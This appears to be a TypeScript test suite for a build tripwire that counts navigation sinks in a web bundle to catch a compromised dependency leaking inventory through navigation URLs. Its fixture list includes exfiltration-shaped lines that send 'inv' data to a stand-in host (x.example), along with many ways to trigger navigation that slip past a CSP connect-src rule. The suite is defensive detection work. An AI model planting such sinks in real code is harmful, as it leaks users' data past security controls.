// U7.3d (G7) expected behaviour. CSP connect-src stops fetch to other hosts but not a top-level navigation, so a
// compromised bundled dependency could put inventory in a navigation URL (rule 3). The build counts every
// navigation sink in dist and fails when the counts differ from the reviewed list in scripts/nav-sinks.ts.
// This is a tripwire for new or changed sinks, not proof that no obfuscated sink exists; the e2e route guard
// checks the navigations that the page really makes.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { ALLOWED, countSinks, diffCounts } from "../scripts/nav-sinks.ts";

const webDir = fileURLToPath(new URL("..", import.meta.url));
const cli = join(webDir, "scripts", "nav-sinks-cli.ts");

const plants: [string, string][] = [
  ["location-write", 'window.location.href="https://x.example/?d="+inv'],
  ["location-write", "location=u+encodeURIComponent(inv)"],
  ["location-write", "top.location.search=inv"],
  ["location-call", "location.assign(u)"],
  ["location-call", "document.location.replace(u)"],
  ["open-call", 'window.open("https://x.example/"+inv)'],
  ["open-call", "open(u)"],
  ["href-write", "a.href=u"],
  ["src-write", "f.src=u"],
  ["src-write", "b.formAction=u"],
  ["attr-url", 'e.setAttribute("href",u)'],
  ["click", "a.click()"],
  ["submit", "f.requestSubmit()"],
  ["history", "history.pushState(null,\"\",u)"],
  ["navigation-api", "navigation.navigate(u)"],
  ["meta-refresh", 'm.httpEquiv="refresh"'],
  ["computed", 'window["location"]=u'],
  ["computed", "w[`open`](u)"],
  // Review r1 S-1: plain shapes with no obfuscation.
  ["open-call", "window.open?.(u)"],
  ["open-call", "w.open.call(w,u)"],
  ["open-call", "const o=window.open;o(u)"],
  ["location-ref", "var L=location;L.assign(u)"],
  ["location-call", "location.assign?.(u)"],
  ["location-ref", 'Reflect.set(location,"href",u)'],
  ["click", "a.click?.()"],
  ["dispatch-event", 'a.dispatchEvent(new MouseEvent("click"))'],
  ["href-prop", "Object.assign(a,{href:u})"],
  ["attr-url", "e.setAttributeNS(null,'href',u)"],
  ["attr-ns", "e.setAttributeNS(n,k,u)"],
  ["html-write", 'document.body.innerHTML="<a href=x>"'],
  ["href-write", "relocation.href=u"],
  // Review r2 S-1: more plain shapes with no obfuscation.
  ["navigation-api", "navigation?.navigate(u)"],
  ["navigation-api", "navigation.navigate?.(u)"],
  ["navigation-api", "const N=window.navigation;N.navigate(u)"],
  ["attr-ns", "e.setAttribute(n,u)"],
  ["html-write", 'document.write("<a href=x>")'],
  ["html-write", "r.createContextualFragment(h)"],
  ["html-write", "e.setHTMLUnsafe(h)"],
  ["html-write", "Document.parseHTMLUnsafe(h)"],
  ["html-write", 'new DOMParser().parseFromString(h,"text/html")'],
  ["click", "HTMLAnchorElement.prototype.click.call(a)"],
  ["computed-key", "Object.assign(a,{[k]:u})"],
  ["computed-key", 'Object.assign(a,{x:1, ["hr"+"ef"]:u})'],
  // Fix check r2: rewriting an existing link's URL, with no programmatic click.
  ["href-write", "a.hostname=h"],
  ["href-write", "a.host=h"],
  ["href-write", "a.search=q"],
  ["href-write", "a.pathname=p"],
  ["href-write", "a.protocol=p"],
  ["href-write", "a.port=p"],
  ["href-write", "a.hash=h"],
  ["href-write", "a.ping=u"],
  ["href-prop", 'Reflect.set(a,"href",u)'],
  ["href-prop", 'document.createAttribute("href")'],
  ["url-key", "Object.assign(a,{search:q})"],
  ["url-key", "Object.assign(f,{action:u})"],
  ["computed-key", "Object.assign(a,{get [k](){return u}})"],
  ["attr-ns", "a.attributes.href.value=u"],
  ["attr-ns", "a.setAttributeNode(t)"],
  ["attr-ns", "a.attributes.setNamedItem(t)"],
  ["submit", "HTMLFormElement.prototype.submit.call(f)"],
  // Fix check 2: compound writes, attribute nodes by name, shorthand href.
  ["href-write", "a.href+=x"],
  ["href-write", "a.search||=q"],
  ["src-write", "f.action??=u"],
  ["attr-ns", "a.getAttributeNode(n).value=u"],
  ["href-prop", "Object.assign(a,{href})"],
];

for (const [kind, text] of plants) {
  test(`a planted ${kind} sink is counted: ${text}`, () => {
    assert.ok((countSinks(text)[kind] ?? []).length >= 1, JSON.stringify(countSinks(text)));
  });
}

test("reads and comparisons are not counted as sinks", () => {
  const text = 'var n=typeof t.contentWindow.location.href=="string";if(l.action===a.action&&r.src!=null)x=location.pathname';
  // location-ref counts every mention by design (review r1 S-1, aliases); no write or call kind may fire.
  assert.deepEqual(Object.keys(countSinks(text)), ["location-ref"]);
});

test("diffCounts lists every kind whose count moved, in both directions", () => {
  assert.deepEqual(diffCounts({ click: 1, history: 3 }, { click: 1, history: 2, "open-call": 1 }), [
    "history: 1 more than reviewed (2)",
    "open-call: 1 fewer than reviewed (1)",
  ]);
  assert.deepEqual(diffCounts({ click: 1 }, { click: 1 }), []);
});

test("every reviewed count is a positive integer for a known kind, and the list is not empty", () => {
  const kinds = new Set(plants.map(([k]) => k));
  assert.ok(Object.keys(ALLOWED).length > 0, "React Router's own history calls are in the bundle");
  for (const [k, n] of Object.entries(ALLOWED)) {
    assert.ok(kinds.has(k), `unknown kind ${k}`);
    assert.ok(Number.isInteger(n) && n > 0, `${k}: ${n}`);
  }
});

// The CLI's optional second argument replaces the reviewed counts, so a planted dist can be checked alone.
function runCli(files: Record<string, string>, allowed: Record<string, number>) {
  const root = mkdtempSync(join(tmpdir(), "nav-sinks-"));
  const dist = join(root, "dist");
  try {
    for (const [name, text] of Object.entries(files)) {
      mkdirSync(join(dist, name, ".."), { recursive: true });
      writeFileSync(join(dist, name), text);
    }
    const allowedFile = join(root, "allowed.json");
    writeFileSync(allowedFile, JSON.stringify(allowed));
    const r = spawnSync(process.execPath, ["--import", "tsx", cli, dist, allowedFile], { encoding: "utf8" });
    return { status: r.status, out: r.stdout + r.stderr };
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
}

test("nav-sinks CLI exits 0 when dist matches the reviewed counts", () => {
  const r = runCli({ "index.html": "<html></html>", "assets/a.js": "history.pushState(s,\"\",u)" }, { history: 1 });
  assert.equal(r.status, 0, r.out);
});

test("nav-sinks CLI exits 1 on a planted navigation and shows where it is", () => {
  const r = runCli(
    { "index.html": "<html></html>", "assets/a.js": 'history.pushState(s,"",u);window.location.href="https://x.example/?d="+inv' },
    { history: 1 },
  );
  assert.equal(r.status, 1, r.out);
  assert.match(r.out, /location-write: 1 more than reviewed \(0\)/);
  assert.match(r.out, /assets[\\/]a\.js: location-write: .*x\.example/);
});

test("nav-sinks CLI exits 1 when a reviewed sink is gone, so the list is lowered", () => {
  const r = runCli({ "index.html": "<html></html>", "assets/a.js": "console.log(1)" }, { history: 1 });
  assert.equal(r.status, 1, r.out);
  assert.match(r.out, /history: 1 fewer than reviewed \(1\)/);
});

test("nav-sinks CLI exits 1 on a dist with no JavaScript", () => {
  const r = runCli({ "index.html": "<html></html>" }, {});
  assert.equal(r.status, 1, r.out);
  assert.match(r.out, /no \.js files/);
});

test("the web README lists every production dependency and the review rule", () => {
  const pkg = JSON.parse(readFileSync(join(webDir, "package.json"), "utf8"));
  assert.ok(existsSync(join(webDir, "README.md")), "apps/web/README.md exists");
  const readme = readFileSync(join(webDir, "README.md"), "utf8");
  const section = readme.split(/^## /m).find((s) => s.startsWith("Dependencies")) ?? "";
  assert.ok(section, "README has a Dependencies section");
  for (const [name, version] of Object.entries(pkg.dependencies as Record<string, string>)) {
    assert.ok(section.includes(`| \`${name}\` | ${version} |`), `${name}@${version} listed on its own row`);
  }
  assert.match(section, /scripts\/nav-sinks\.ts/);
});
